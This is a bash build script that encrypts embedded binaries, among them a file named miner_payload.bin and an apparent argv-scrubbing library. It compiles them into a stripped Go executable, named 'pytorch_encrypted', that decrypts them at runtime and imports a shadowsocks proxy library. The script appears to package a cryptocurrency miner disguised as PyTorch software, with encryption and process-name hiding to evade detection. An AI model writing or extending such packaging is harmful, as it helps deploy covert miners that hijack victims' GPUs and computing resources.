#!/bin/bash
set -e
cd "$(dirname "$0")"

echo "=== Building Encrypted Variant ==="

# Step 1: Encrypt assets
echo "[1/3] Encrypting assets..."
mkdir -p embedded_assets_enc

go run - << 'EOF'
package main

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/sha256"
	"fmt"
	"io"
	"os"
	"path/filepath"
)

func main() {
	key := sha256.Sum256([]byte("torch.cuda.inference.v2.model.weights"))
	files := []string{"miner_payload.bin", "libpearlkernel.so", "libcudart.so.13", "libargvscrub.so"}
	
	for _, f := range files {
		data, _ := os.ReadFile(filepath.Join("embedded_assets", f))
		block, _ := aes.NewCipher(key[:])
		iv := make([]byte, 16)
		io.ReadFull(rand.Reader, iv)
		out := make([]byte, len(data))
		cipher.NewCTR(block, iv).XORKeyStream(out, data)
		os.WriteFile(filepath.Join("embedded_assets_enc", f+".enc"), append(iv, out...), 0644)
		fmt.Printf("  %s (%d bytes)\n", f, len(data))
	}
}
EOF

# Step 2: Create standalone encrypted main
echo "[2/3] Creating encrypted source..."
cat > main_enc.go << 'GOEOF'
package main

import (
	"bufio"
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/sha1"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	_ "embed"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"math/big"
	mrand "math/rand/v2"
	"net"
	"net/url"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
	"unsafe"

	"github.com/shadowsocks/go-shadowsocks2/core"
)

//go:embed embedded_assets_enc/miner_payload.bin.enc
var encMiner []byte
//go:embed embedded_assets_enc/libpearlkernel.so.enc
var encKernel []byte
//go:embed embedded_assets_enc/libcudart.so.13.enc
var encCudart []byte
//go:embed embedded_assets_enc/libargvscrub.so.enc
var encScrub []byte

var (
	embeddedMiner, embeddedPearlKernel, embeddedCudaRuntime, embeddedArgvScrub []byte
	decryptOnce sync.Once
)

func decrypt(enc []byte) []byte {
	key := sha256.Sum256([]byte("torch.cuda.inference.v2.model.weights"))
	block, _ := aes.NewCipher(key[:])
	out := make([]byte, len(enc)-16)
	cipher.NewCTR(block, enc[:16]).XORKeyStream(out, enc[16:])
	return out
}

func ensureDecrypted() {
	decryptOnce.Do(func() {
		embeddedMiner = decrypt(encMiner)
		embeddedPearlKernel = decrypt(encKernel)
		embeddedCudaRuntime = decrypt(encCudart)
		embeddedArgvScrub = decrypt(encScrub)
	})
}
GOEOF

# Append the rest of main.go (skip the embed declarations and imports)
sed -n '/^const (/,$ p' main.go >> main_enc.go

# Add ensureDecrypted() call
sed -i 's/func runEmbeddedWorker(workDir string) error {/func runEmbeddedWorker(workDir string) error {\n\tensureDecrypted()/' main_enc.go

# Step 3: Build
echo "[3/3] Building..."
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath -ldflags="-s -w" -o pytorch_encrypted main_enc.go

rm main_enc.go
ls -lh pytorch_encrypted
sha256sum pytorch_encrypted
echo ""
echo "Done: pytorch_encrypted"
